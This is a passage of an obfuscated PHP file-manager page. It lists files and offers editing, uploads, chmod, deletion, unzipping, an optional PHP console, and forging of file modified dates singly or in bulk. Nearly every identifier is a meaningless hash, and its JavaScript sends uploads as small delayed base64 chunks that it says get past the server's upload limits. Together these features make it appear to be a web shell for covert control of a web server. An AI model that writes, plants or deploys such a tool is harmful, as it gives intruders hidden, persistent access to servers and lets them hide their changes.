if ($_59b5d4 === 0) { $_59b5d4 = strcasecmp($_1b3ade["name"], $_d8cb1f['name']); }
return $_8914cb === 'desc' ? -$_59b5d4 : $_59b5d4;
};
usort($_b2a0ef, $_133400);
usort($_5589fb, $_133400);
$_67ccf0 = array_merge($_b2a0ef, $_5589fb);
$_bef41b = array(); $_e02cd4 = '';
foreach (explode('/', $_269d6c) as $_32a310) {
if ($_32a310 === '') { continue; }
$_e02cd4 = ($_e02cd4 === '' ? $_32a310 : $_e02cd4 . '/' . $_32a310);
$_bef41b[] = array("name" => $_32a310, "rel" => $_e02cd4);
}
$_8feca6 = array();
if ($_67ccf0) { _f0b49081b(_f28fa10f5(), '', 0, $_8feca6); }
function _ff596942b($_76d10a, $_c1f3e0, $_ac27fb, $_8914cb, $_269d6c) {
$_5b45b0 = ($_ac27fb === $_76d10a && $_8914cb === "asc") ? "desc" : "asc";
$_0ffb57 = array("sort" => $_76d10a, 'dir' => $_5b45b0);
if ($_269d6c !== '') { $_0ffb57['p'] = $_269d6c; }
$_1a8bd6 = $_ac27fb === $_76d10a ? ($_8914cb === 'asc' ? " \xe2\x96\xb2" : " \xe2\x96\xbc") : "";
return "<a href=\"" . _ff89c2880(_fdf1b8e05($_0ffb57)) . "\">" . _ff89c2880($_c1f3e0) . $_1a8bd6 . "</a>";
}
_ffc55e61f(FM_TITLE . " \xc2\xb7 /" . $_269d6c);
echo "<div class=\"wrap\">";
echo '<div class="top"><div class="brand"><span class="dot"></span>', _ff89c2880(FM_TITLE), "</div>";
echo '<div class="spacer"></div>';
echo '<span class="who">', _ff89c2880(_f0e1cd9e6()), "</span>";
echo '<form method="post" action="', _ff89c2880(_fdf1b8e05()), '" style="margin:0">', _fd9e9a502(),
"<input type=\"hidden\" name=\"a\" value=\"logout\"><button class=\"btn sm\" type=\"submit\">Log out</button></form>";
echo "</div>";
_ffa6596bc();
echo "<div class=\"card\">";
echo "<div class=\"bar\">";
echo "<button class=\"btn sm primary\" type=\"button\" onclick=\"fmModal('m-newfile')\"><span>\xef\xbc\x8b</span> New file</button>";
echo "<button class=\"btn sm\" type=\"button\" onclick=\"fmModal('m-newdir')\"><span>\xf0\x9f\x93\x81</span> New folder</button>";
echo "<button class=\"btn sm\" type=\"button\" onclick=\"fmModal('m-upload')\"><span>\xe2\xa4\xb4</span> Upload</button>";
if (FM_ALLOW_PHP_CONSOLE) {
echo '<a class="btn sm" href="', _ff89c2880(_fdf1b8e05(array_merge(array("view" => "console"), $_269d6c !== "" ? array('p' => $_269d6c) : array()))), "\"><span>\xe2\x9a\xa1</span> Console</a>";
}
echo '<form method="get" action="', _ff89c2880(_ffbcdad95()), "\" class=\"searchform\">";
if ($_269d6c !== "") { echo "<input type=\"hidden\" name=\"p\" value=\"", _ff89c2880($_269d6c), "\">"; }
echo "<input type=\"text\" name=\"q\" value=\"", _ff89c2880($_93f644), "\" placeholder=\"Search files\xe2\x80\xa6\" autocomplete=\"off\">";
echo "<button class=\"btn sm\" type=\"submit\"><span>\xf0\x9f\x94\x8d</span> Search</button>";
if ($_9d2ef0) { echo '<a class="btn sm" href="', _ff89c2880(_fdf1b8e05($_269d6c !== '' ? array("p" => $_269d6c) : array())), '">Clear</a>'; }
echo "</form>";
echo "<input class=\"filter\" id=\"filter\" type=\"text\" placeholder=\"Filter shown\xe2\x80\xa6\" oninput=\"fmFilter(this.value)\" autocomplete=\"off\">";
echo '</div>';
echo '<div class="crumbs"><a href="', _ff89c2880(_fdf1b8e05(array('p' => ""))), "\">\xf0\x9f\x96\xa5 /</a>";
foreach ($_bef41b as $_54f2fe => $_7bf603) {
echo '<span class="sep">/</span>';
if ($_54f2fe === count($_bef41b) - 1) { echo "<span class=\"cur\">", _ff89c2880($_7bf603["name"]), '</span>'; }
else { echo "<a href=\"", _ff89c2880(_fdf1b8e05(array("p" => $_7bf603['rel']))), '">', _ff89c2880($_7bf603["name"]), '</a>'; }
}
echo "</div>";
if ($_9d2ef0) {
$_a6c1c0 = count($_67ccf0);
echo "<div class=\"crumbs\" style=\"color:var(--mut)\">Search results for \xe2\x80\x9c<b style=\"color:var(--fg)\">", _ff89c2880($_93f644),
"</b>\xe2\x80\x9d in /", _ff89c2880($_269d6c), " \xe2\x80\x94 ", $_a6c1c0, ($_a6c1c0 >= 2000 ? "+" : ""), ' match(es)',
$_a6c1c0 >= 2000 ? " (showing first 2000)" : "", '</div>';
}
echo '<form id="bulkform" method="post" action="', _ff89c2880(_fdf1b8e05()), "\">", _fd9e9a502();
if ($_269d6c !== '') { echo '<input type="hidden" name="p" value="', _ff89c2880($_269d6c), '">'; }
echo '<input type="hidden" name="a" value="bulk">';
echo '<input type="hidden" name="op" id="bulkop" value="">';
echo "<input type=\"hidden\" name=\"dest\" id=\"bulkdest\" value=\"\">";
echo "<input type=\"hidden\" name=\"find\" id=\"bulkfind\" value=\"\">";
echo '<input type="hidden" name="replace" id="bulkreplace" value="">';
echo '<input type="hidden" name="btime" id="bulkbtime" value="">';
echo "<table><thead><tr>";
echo '<th class="c1"><input type="checkbox" id="checkall" onclick="fmAll(this.checked)" title="Select all"></th>';
echo "<th>", _ff596942b("name", 'Name', $_ac27fb, $_8914cb, $_269d6c), "</th>";
echo "<th class=\"sz\">", _ff596942b('size', 'Size', $_ac27fb, $_8914cb, $_269d6c), "</th>";
echo '<th class="dt">', _ff596942b("date", 'Modified', $_ac27fb, $_8914cb, $_269d6c), '</th>';
echo '<th class="pm">Perms</th>';
echo '<th style="width:44px"></th>';
echo "</tr></thead><tbody>";
if ($_269d6c !== "" && !$_9d2ef0) {
$_238fa9 = _f2a2f0d5f(dirname($_5fbdfc));
echo "<tr><td class=\"c1\"></td><td class=\"nm\" colspan=\"5\"><a href=\"",
_ff89c2880(_fdf1b8e05($_238fa9 !== "" ? array('p' => $_238fa9) : array())), "\"><span class=\"ico\">\xe2\x86\xa9</span> ..</a></td></tr>";
}
if (!$_67ccf0) {
echo "<tr><td></td><td colspan=\"5\" style=\"color:var(--mut);padding:22px 10px\">",
$_9d2ef0 ? 'No files match your search.' : 'This folder is empty.', "</td></tr>";
}
foreach ($_67ccf0 as $_59b5d4) {
$_c0fb3a = $_59b5d4['rel'];
$_1bb361 = _ff89c2880(json_encode($_c0fb3a));
$_02d370 = !$_59b5d4["dir"];
$_22a1f5 = $_59b5d4['dir'] ? _fdf1b8e05(array('p' => $_c0fb3a)) : _fdf1b8e05(array("view" => "edit", "f" => $_c0fb3a));
$_6d0c4d = $_59b5d4['dir'] ? "\xf0\x9f\x93\x81" : ($_59b5d4["link"] ? "\xf0\x9f\x94\x97" : (_f347e347e($_59b5d4['abs']) ? "\xf0\x9f\x96\xbc" : "\xf0\x9f\x93\x84"));
echo '<tr data-name="', _ff89c2880(strtolower($_59b5d4["label"])), '">';
echo '<td class="c1"><input type="checkbox" name="sel[]" value="', _ff89c2880($_c0fb3a), "\" class=\"rowchk\" onclick=\"fmSync()\"></td>";
echo "<td class=\"nm\"><span class=\"ico\">", $_6d0c4d, "</span><a href=\"", _ff89c2880($_22a1f5), "\">", _ff89c2880($_59b5d4['label']), '</a>';
if ($_59b5d4['link']) { echo " <span class=\"tag\">symlink</span>"; }
if (!$_59b5d4['write']) { echo ' <span class="tag ro">read-only</span>'; }
echo '</td>';
echo '<td class="sz">', $_59b5d4['dir'] ? "&mdash;" : _ff89c2880(_fde0aabad($_59b5d4["size"])), '</td>';
echo "<td class=\"dt\">", $_59b5d4['mtime'] ? _ff89c2880(date('Y-m-d H:i', $_59b5d4["mtime"])) : "&mdash;", '</td>';
echo '<td class="pm"><button type="button" title="Change permissions" onclick=\'fmChmod(', $_1bb361, ",\"", _ff89c2880($_59b5d4['perms']), '",', $_59b5d4["dir"] ? "true" : 'false', ")'>", _ff89c2880($_59b5d4["perms"]), "</button></td>";
echo "<td><details class=\"menu\"><summary>\xe2\x8b\xaf</summary><div class=\"pop\">";
$_335b6c = _f46e4a436();
$_66974c = $_02d370 && strtolower(pathinfo($_59b5d4["name"], PATHINFO_EXTENSION)) === "zip";
if ($_02d370) {
echo "<a href=\"", _ff89c2880(_fdf1b8e05(array('view' => "edit", "f" => $_c0fb3a))), "\">\xe2\x9c\x8e Edit</a>";
echo '<a href="', _ff89c2880(_fdf1b8e05(array('view' => 'download', "f" => $_c0fb3a))), "\">\xe2\xa4\x93 Download</a>";
if ($_335b6c && $_66974c) {
echo "<button type=\"button\" onclick='fmUnzip(", $_1bb361, ",", _ff89c2880(json_encode($_59b5d4['name'])), ")'>\xf0\x9f\x97\x9c Unzip here</button>";
}
$_b9afcd = _facb1b06c($_59b5d4["abs"]);
if ($_b9afcd !== null) { echo "<a href=\"", _ff89c2880($_b9afcd), "\" target=\"_blank\" rel=\"noopener\">\xf0\x9f\x94\x97 Open URL</a>"; }
} else {
echo '<a href="', _ff89c2880(_fdf1b8e05(array("p" => $_c0fb3a))), "\">\xf0\x9f\x93\x82 Open</a>";
if ($_335b6c) { echo "<a href=\"", _ff89c2880(_fdf1b8e05(array('view' => 'zip', 'f' => $_c0fb3a))), "\">\xf0\x9f\x97\x9c Download ZIP</a>"; }
}
echo '<button type="button" onclick=\'fmRename(', $_1bb361, ',', _ff89c2880(json_encode($_59b5d4['name'])), ")'>\xe2\x9c\x8f Rename</button>";
echo '<button type="button" onclick=\'fmChmod(', $_1bb361, ",\"", _ff89c2880($_59b5d4['perms']), '",', $_59b5d4["dir"] ? 'true' : 'false', ")'>\xf0\x9f\x94\x90 Permissions</button>";
echo "<button type=\"button\" onclick='fmTouch(", $_1bb361, ',', (int)$_59b5d4["mtime"], ")'>\xf0\x9f\x95\x92 Date / time</button>";
echo '<hr>';
echo "<button type=\"button\" class=\"rm\" onclick='fmDelete(", $_1bb361, ",", _ff89c2880(json_encode($_59b5d4["name"])), ")'>\xf0\x9f\x97\x91 Delete</button>";
echo '</div></details></td>';
echo '</tr>';
}
echo "</tbody></table>";
echo "<div class=\"selbar\" id=\"selbar\">";
echo "<span class=\"n\"><span id=\"selcount\">0</span> selected</span>";
echo '<span style="flex:1"></span>';
echo "<button class=\"btn sm\" type=\"button\" onclick=\"fmBulkMove()\">Move\xe2\x80\xa6</button>";
echo "<button class=\"btn sm\" type=\"button\" onclick=\"fmBulkRename()\">Bulk rename\xe2\x80\xa6</button>";
echo "<button class=\"btn sm\" type=\"button\" onclick=\"fmBulkTouch()\">Set date\xe2\x80\xa6</button>";
if (_f46e4a436()) { echo '<button class="btn sm" type="button" onclick="fmBulkZip()">Download ZIP</button>'; }
echo "<button class=\"btn sm danger\" type=\"button\" onclick=\"fmBulkDelete()\">Delete</button>";
echo '<button class="btn sm" type="button" onclick="fmAll(false)">Clear</button>';
echo "</div>";
echo '</form>';
echo "</div>";
echo '<p class="hint">Managing <code>', _ff89c2880($_5fbdfc), "</code> \xe2\x80\x94 everything above this folder is off-limits.",
FM_IDLE_MINUTES > 0 ? " Idle sessions log out after " . (int)FM_IDLE_MINUTES . " minutes." : '', "</p>";
$_42855f = _ff89c2880(fm_csrf());
$_829af9 = _ff89c2880(_fdf1b8e05());
$_d5aaf7 = $_269d6c !== '' ? '<input type="hidden" name="p" value="' . _ff89c2880($_269d6c) . '">' : "";
echo "<div class=\"mask\" id=\"m-newfile\"><div class=\"modal\"><form method=\"post\" action=\"", $_829af9, "\">",
'<input type="hidden" name="csrf" value="', $_42855f, '"><input type="hidden" name="a" value="mkfile">', $_d5aaf7,
'<h3>New file</h3><label class="f">File name</label>',
'<input type="text" name="name" required autocomplete="off" placeholder="index.html">',
"<div class=\"foot\"><button class=\"btn\" type=\"button\" onclick=\"fmClose()\">Cancel</button>",
'<button class="btn primary" type="submit">Create</button></div></form></div></div>';
echo "<div class=\"mask\" id=\"m-newdir\"><div class=\"modal\"><form method=\"post\" action=\"", $_829af9, '">',
"<input type=\"hidden\" name=\"csrf\" value=\"", $_42855f, '"><input type="hidden" name="a" value="mkdir">', $_d5aaf7,
"<h3>New folder</h3><label class=\"f\">Folder name</label>",
'<input type="text" name="name" required autocomplete="off" placeholder="assets">',
"<div class=\"foot\"><button class=\"btn\" type=\"button\" onclick=\"fmClose()\">Cancel</button>",
"<button class=\"btn primary\" type=\"submit\">Create</button></div></form></div></div>";
echo '<div class="mask" id="m-upload"><div class="modal"><form id="upform" method="post" enctype="multipart/form-data" action="', $_829af9, '">',
'<input type="hidden" name="csrf" value="', $_42855f, '"><input type="hidden" name="a" value="upload">', $_d5aaf7,
"<h3>Upload files</h3><p class=\"path\">into /", _ff89c2880($_269d6c), '</p>',
"<input type=\"file\" id=\"upfiles\" name=\"files[]\" multiple required>",
'<label class="chk"><input type="checkbox" id="upchunk"> Chunked upload &nbsp;<span style="color:var(--mut)">(for low-memory servers)</span></label>',
"<p class=\"hint\">Server limits: upload_max_filesize = <b>", _ff89c2880(ini_get('upload_max_filesize')),
"</b>, post_max_size = <b>", _ff89c2880(ini_get("post_max_size")), "</b>. ",
"Chunked mode sends each file in ", (int)FM_CHUNK_CHARS, '-character pieces (', (int)FM_CHUNK_DELAY_MS,
'ms apart) and is not bound by those limits.</p>',
'<div id="upprog" style="display:none;margin-top:4px"></div>',
"<div class=\"foot\"><button class=\"btn\" type=\"button\" onclick=\"fmClose()\">Cancel</button>",
'<button class="btn primary" id="upbtn" type="submit">Upload</button></div></form></div></div>';
echo "<div class=\"mask\" id=\"m-rename\"><div class=\"modal\"><form method=\"post\" action=\"", $_829af9, '">',
'<input type="hidden" name="csrf" value="', $_42855f, '"><input type="hidden" name="a" value="rename">', $_d5aaf7,
"<input type=\"hidden\" name=\"path\" id=\"rn-path\">",
'<h3>Rename</h3><label class="f">New name</label>',
'<input type="text" name="name" id="rn-name" required autocomplete="off">',
"<div class=\"foot\"><button class=\"btn\" type=\"button\" onclick=\"fmClose()\">Cancel</button>",
"<button class=\"btn primary\" type=\"submit\">Rename</button></div></form></div></div>";
echo '<div class="mask" id="m-delete"><div class="modal"><form method="post" action="', $_829af9, '">',
'<input type="hidden" name="csrf" value="', $_42855f, '"><input type="hidden" name="a" value="delete">', $_d5aaf7,
"<input type=\"hidden\" name=\"path\" id=\"del-path\">",
"<h3>Delete</h3><p id=\"del-msg\" class=\"path\"></p>",
'<div class="msg err" style="margin:0">This cannot be undone. Folders are deleted with everything inside them.</div>',
"<div class=\"foot\"><button class=\"btn\" type=\"button\" onclick=\"fmClose()\">Cancel</button>",
"<button class=\"btn danger\" type=\"submit\">Delete</button></div></form></div></div>";
echo '<div class="mask" id="m-chmod"><div class="modal"><form method="post" action="', $_829af9, '">',
'<input type="hidden" name="csrf" value="', $_42855f, '"><input type="hidden" name="a" value="chmod">', $_d5aaf7,
'<input type="hidden" name="path" id="cm-path">',
'<h3>Permissions</h3><p class="path" id="cm-name"></p>',
"<label class=\"f\">Octal mode (e.g. 644 for files, 755 for folders)</label>",
"<input type=\"text\" class=\"mono\" name=\"mode\" id=\"cm-mode\" required pattern=\"[0-7]{3,4}\" maxlength=\"4\" placeholder=\"644\">",
'<label class="chk" id="cm-recwrap"><input type="checkbox" name="recursive" value="1" id="cm-rec"> Apply to all contents (recursive)</label>',
'<div class="foot"><button class="btn" type="button" onclick="fmClose()">Cancel</button>',
'<button class="btn primary" type="submit">Apply</button></div></form></div></div>';
echo "<div class=\"mask\" id=\"m-touch\"><div class=\"modal\"><form method=\"post\" action=\"", $_829af9, '">',
'<input type="hidden" name="csrf" value="', $_42855f, "\"><input type=\"hidden\" name=\"a\" value=\"touch\">", $_d5aaf7,
'<input type="hidden" name="path" id="tc-path">',
"<h3>Set date / time</h3><p class=\"path\" id=\"tc-name\"></p>",
'<label class="f">New modified date &amp; time</label>',
"<input type=\"datetime-local\" name=\"datetime\" id=\"tc-dt\" required>",
'<div class="foot"><button class="btn" type="button" onclick="document.getElementById(\'tc-dt\').value=fmNow()">Now</button>',
"<span style=\"flex:1\"></span><button class=\"btn\" type=\"button\" onclick=\"fmClose()\">Cancel</button>",
'<button class="btn primary" type="submit">Apply</button></div></form></div></div>';
$_3d335c = '<option value="">/ (root)</option>';
foreach ($_8feca6 as $_f2b27c) { $_3d335c .= '<option value="' . _ff89c2880($_f2b27c) . "\">/" . _ff89c2880($_f2b27c) . "</option>"; }
echo "<div class=\"mask\" id=\"m-move\"><div class=\"modal\"><h3>Move selected items</h3>",
"<p class=\"path\"><span id=\"mv-count\">0</span> item(s)</p>",
"<label class=\"f\">Destination folder</label><select id=\"mv-dest\">", $_3d335c, '</select>',
'<div class="foot"><button class="btn" type="button" onclick="fmClose()">Cancel</button>',
"<button class=\"btn primary\" type=\"button\" onclick=\"fmDoMove()\">Move</button></div></div></div>";
echo '<div class="mask" id="m-brename"><div class="modal"><h3>Bulk rename</h3>',
"<p class=\"path\"><span id=\"br-count\">0</span> item(s) \xe2\x80\x94 replaces text in each file name</p>",
"<label class=\"f\">Find</label><input type=\"text\" id=\"br-find\" autocomplete=\"off\" placeholder=\"IMG_\">",
"<label class=\"f\">Replace with</label><input type=\"text\" id=\"br-repl\" autocomplete=\"off\" placeholder=\"photo-\">",
'<div class="foot"><button class="btn" type="button" onclick="fmClose()">Cancel</button>',
"<button class=\"btn primary\" type=\"button\" onclick=\"fmDoBrename()\">Rename</button></div></div></div>";
echo '<div class="mask" id="m-btouch"><div class="modal"><h3>Set date / time</h3>',
"<p class=\"path\"><span id=\"bt-count\">0</span> item(s) will get this modified date</p>",
"<label class=\"f\">New modified date &amp; time</label>",
"<input type=\"datetime-local\" id=\"bt-dt\">",
"<div class=\"foot\"><button class=\"btn\" type=\"button\" onclick=\"document.getElementById('bt-dt').value=fmNow()\">Now</button>",
"<span style=\"flex:1\"></span><button class=\"btn\" type=\"button\" onclick=\"fmClose()\">Cancel</button>",
"<button class=\"btn primary\" type=\"button\" onclick=\"fmDoBtouch()\">Apply</button></div></div></div>";
echo "<div class=\"mask\" id=\"m-bdelete\"><div class=\"modal\"><h3>Delete selected items</h3>",
'<p class="path"><span id="bd-count">0</span> item(s) will be permanently deleted.</p>',
"<div class=\"msg err\" style=\"margin:0\">This cannot be undone. Selected folders are deleted with all their contents.</div>",
"<div class=\"foot\"><button class=\"btn\" type=\"button\" onclick=\"fmClose()\">Cancel</button>",
"<button class=\"btn danger\" type=\"button\" onclick=\"fmDoBdelete()\">Delete</button></div></div></div>";
if (_f46e4a436()) {
echo "<div class=\"mask\" id=\"m-unzip\"><div class=\"modal\"><form method=\"post\" action=\"", $_829af9, "\">",
'<input type="hidden" name="csrf" value="', $_42855f, "\"><input type=\"hidden\" name=\"a\" value=\"unzip\">", $_d5aaf7,
'<input type="hidden" name="path" id="uz-path">',
"<h3>Unzip archive</h3><p class=\"path\" id=\"uz-name\"></p>",
'<div class="msg info" style="margin:0">The contents are extracted into a new folder next to the archive.</div>',
"<div class=\"foot\"><button class=\"btn\" type=\"button\" onclick=\"fmClose()\">Cancel</button>",
"<button class=\"btn primary\" type=\"submit\">Unzip</button></div></form></div></div>";
}
echo "</div>";
?>
<script>
(function () {
  "use strict";
  var openMask = null;
  window.fmModal = function (id) {
    var m = document.getElementById(id);
    if (!m) return;
    if (openMask) openMask.classList.remove("on");
    m.classList.add("on");
    openMask = m;
    var f = m.querySelector("input:not([type=hidden]),select,textarea");
    if (f) setTimeout(function(){ f.focus(); }, 40);
  };
  window.fmClose = function () { if (openMask) { openMask.classList.remove("on"); openMask = null; } };
  document.addEventListener("keydown", function (e) { if (e.key === "Escape") fmClose(); });
  Array.prototype.forEach.call(document.querySelectorAll(".mask"), function (m) {
    m.addEventListener("mousedown", function (e) { if (e.target === m) fmClose(); });
  });

  /* close row menus when clicking elsewhere */
  document.addEventListener("click", function (e) {
    Array.prototype.forEach.call(document.querySelectorAll("details.menu[open]"), function (d) {
      if (!d.contains(e.target)) d.removeAttribute("open");
    });
  });

  /* single-item actions -------------------------------------------------- */
  window.fmRename = function (path, name) {
    document.getElementById("rn-path").value = path;
    document.getElementById("rn-name").value = name;
    fmModal("m-rename");
  };
  window.fmDelete = function (path, name) {
    document.getElementById("del-path").value = path;
    document.getElementById("del-msg").textContent = "Delete “" + name + "”?";
    fmModal("m-delete");
  };
  window.fmChmod = function (path, perms, isDir) {
    document.getElementById("cm-path").value = path;
    document.getElementById("cm-name").textContent = "/" + path;
    document.getElementById("cm-mode").value = perms;
    document.getElementById("cm-recwrap").style.display = isDir ? "" : "none";
    document.getElementById("cm-rec").checked = false;
    fmModal("m-chmod");
  };
  function pad(n){ return (n < 10 ? "0" : "") + n; }
  function toLocal(ts) {
    var d = ts ? new Date(ts * 1000) : new Date();
    return d.getFullYear() + "-" + pad(d.getMonth()+1) + "-" + pad(d.getDate()) +
           "T" + pad(d.getHours()) + ":" + pad(d.getMinutes());
  }
  window.fmNow = function () { return toLocal(0); };
  window.fmTouch = function (path, mtime) {
    document.getElementById("tc-path").value = path;
    document.getElementById("tc-name").textContent = "/" + path;
    document.getElementById("tc-dt").value = toLocal(mtime);
    fmModal("m-touch");
  };

  /* selection ------------------------------------------------------------ */
  function checks() { return Array.prototype.slice.call(document.querySelectorAll(".rowchk")); }
  function selected() { return checks().filter(function (c) { return c.checked; }); }
  window.fmSync = function () {
    var n = selected().length, total = checks().length;
    document.getElementById("selcount").textContent = n;
    document.getElementById("selbar").classList.toggle("on", n > 0);
    var all = document.getElementById("checkall");
    all.checked = n > 0 && n === total;
    all.indeterminate = n > 0 && n < total;
  };
  window.fmAll = function (on) {
    checks().forEach(function (c) { if (c.parentNode.parentNode.style.display !== "none") c.checked = on; });
    fmSync();
  };
  window.fmFilter = function (q) {
    q = q.toLowerCase();
    Array.prototype.forEach.call(document.querySelectorAll("tbody tr[data-name]"), function (tr) {
      tr.style.display = tr.getAttribute("data-name").indexOf(q) === -1 ? "none" : "";
    });
  };

  /* bulk submit helpers -------------------------------------------------- */
  function submitBulk(op) {
    document.getElementById("bulkop").value = op;
    document.getElementById("bulkform").submit();
  }
  window.fmBulkDelete = function () {
    document.getElementById("bd-count").textContent = selected().length;
    fmModal("m-bdelete");
  };
  window.fmDoBdelete = function () { submitBulk("delete"); };
  window.fmBulkMove = function () {
    document.getElementById("mv-count").textContent = selected().length;
    fmModal("m-move");
  };
  window.fmDoMove = function () {
    document.getElementById("bulkdest").value = document.getElementById("mv-dest").value;
    submitBulk("move");
  };
  window.fmBulkRename = function () {
    document.getElementById("br-count").textContent = selected().length;
    fmModal("m-brename");
  };
  window.fmDoBrename = function () {
    var f = document.getElementById("br-find").value;
    if (!f) { document.getElementById("br-find").focus(); return; }
    document.getElementById("bulkfind").value = f;
    document.getElementById("bulkreplace").value = document.getElementById("br-repl").value;
    submitBulk("rename");
  };
  window.fmBulkTouch = function () {
    document.getElementById("bt-count").textContent = selected().length;
    document.getElementById("bt-dt").value = fmNow();
    fmModal("m-btouch");
  };
  window.fmDoBtouch = function () {
    var v = document.getElementById("bt-dt").value;
    if (!v) { document.getElementById("bt-dt").focus(); return; }
    document.getElementById("bulkbtime").value = v;
    submitBulk("touch");
  };
  window.fmBulkZip = function () { submitBulk("zip"); };   // returns a .zip download; page stays
  window.fmUnzip = function (path, name) {
    var el = document.getElementById("uz-path");
    if (!el) return;
    el.value = path;
    document.getElementById("uz-name").textContent = "/" + path;
    fmModal("m-unzip");
  };

  fmSync();
})();
</script>
<script>
/* Chunked upload — isolated so that on a browser too old for this code, the
 * script simply doesn't attach and the "chunked" tick-box falls back to a
 * normal upload instead of breaking the rest of the page. */
(function () {
  "use strict";
  var upform = document.getElementById("upform");
  if (!upform) return;
  if (typeof Promise === "undefined" || typeof btoa === "undefined" || !window.FileReader) return;

  var UP = {
    chunk: <?php echo (int)FM_CHUNK_CHARS; ?>,
    delay: <?php echo (int)FM_CHUNK_DELAY_MS; ?>,
    csrf:  <?php echo json_encode(fm_csrf()); ?>,
    cwd:   <?php echo json_encode($_269d6c); ?>,
    url:   <?php echo json_encode(_fdf1b8e05()); ?>
  };
  var CH = Math.max(1, UP.chunk);   // bytes per slice (≈ characters for text files)

  function esc(s){ return String(s).replace(/[<>&]/g, function(c){ return {"<":"&lt;",">":"&gt;","&":"&amp;"}[c]; }); }
  function sleep(ms){ return new Promise(function(r){ setTimeout(r, ms); }); }

  // Read ONE slice of the file as base64. Only this slice is ever held in
  // memory, so the file is streamed piece by piece — the whole file is never
  // loaded at once. Each slice is a complete base64 unit the server decodes
  // and appends on its own.
  function readSliceB64(blob){
    return new Promise(function(res, rej){
      var r = new FileReader();
      r.onload  = function(){
        var s = String(r.result), c = s.indexOf(",");   // drop the "data:...;base64," prefix
        res(c >= 0 ? s.slice(c + 1) : "");
      };
      r.onerror = function(){ rej(new Error("could not read the file")); };
      r.readAsDataURL(blob);
    });
  }
  function sliceOf(file){
    if (file.slice)       return function(a, b){ return file.slice(a, b); };
    if (file.webkitSlice) return function(a, b){ return file.webkitSlice(a, b); };
    if (file.mozSlice)    return function(a, b){ return file.mozSlice(a, b); };
    return null;
  }
  function postChunk(params){
    return new Promise(function(res){
      var x = new XMLHttpRequest(), body = [], k;
      x.open("POST", UP.url, true);
      x.setRequestHeader("Content-Type", "application/x-www-form-urlencoded; charset=UTF-8");
      x.onreadystatechange = function(){
        if (x.readyState === 4) {
          try { res(JSON.parse(x.responseText)); }
          catch (e) { res({ ok:false, error:"unexpected server response (HTTP " + x.status + ")" }); }
        }
      };
      for (k in params) { if (params.hasOwnProperty(k)) { body.push(encodeURIComponent(k) + "=" + encodeURIComponent(params[k])); } }
      x.send(body.join("&"));
    });
  }

  function uploadOne(file, onPct){
    var size  = file.size;
    var total = Math.max(1, Math.ceil(size / CH));
    var uid   = "u" + Date.now().toString(36) + Math.random().toString(36).slice(2, 12).replace(/[^a-z0-9]/g, "0");
    var slice = sliceOf(file);
    if (!slice) { return Promise.reject(new Error("this browser can't slice files")); }
    function send(i){
      if (i >= total) return Promise.resolve();
      var start = i * CH, end = size < start + CH ? size : start + CH;
      return readSliceB64(slice(start, end)).then(function(b64){
        return postChunk({ a:"chunk", csrf:UP.csrf, p:UP.cwd, uid:uid, name:file.name,
                           index:i, total:total, data:b64 });
      }).then(function(r){
        if (!r || !r.ok) { throw new Error((r && r.error) || ("chunk " + (i+1) + " of " + total + " failed")); }
        if (onPct) onPct(Math.round(((i+1)/total)*100));
        if (i < total-1 && UP.delay > 0) { return sleep(UP.delay).then(function(){ return send(i+1); }); }
        return send(i+1);
      });
    }
    return send(0);
  }

  upform.addEventListener("submit", function(e){
    var box = document.getElementById("upchunk");
    if (!box || !box.checked) return;          // let the normal multipart upload happen
    e.preventDefault();
    var files = document.getElementById("upfiles").files;
    if (!files || !files.length) return;

    var prog = document.getElementById("upprog"), btn = document.getElementById("upbtn");
    prog.style.display = ""; btn.disabled = true;
    var done = 0, failed = [];

    function next(n){
      if (n >= files.length) {
        if (failed.length) {
          btn.disabled = false;
          prog.innerHTML = '<div class="msg err" style="margin:0">Uploaded ' + done + ' of ' + files.length +
            ', ' + failed.length + ' failed:<br>' + failed.map(esc).join("<br>") + '</div>';
        } else {
          prog.innerHTML = '<div class="msg ok" style="margin:0">All ' + done + ' file(s) uploaded. Reloading…</div>';
          setTimeout(function(){ location.href = UP.cwd ? UP.url + "?p=" + encodeURIComponent(UP.cwd) : UP.url; }, 500);
        }
        return;
      }
      var f = files[n];
      prog.innerHTML = '<div class="msg info" style="margin:0">Uploading <b>' + esc(f.name) + '</b> — ' +
        '<span id="uppct">0</span>%  (' + (n+1) + ' of ' + files.length + ')</div>';
      uploadOne(f, function(p){ var s = document.getElementById("uppct"); if (s) s.textContent = p; })
        .then(function(){ done++; }, function(err){ failed.push(f.name + " — " + err.message); })
        .then(function(){ next(n+1); });
    }
    next(0);
  });
})();
</script>
<?php
_f7cee07ae();
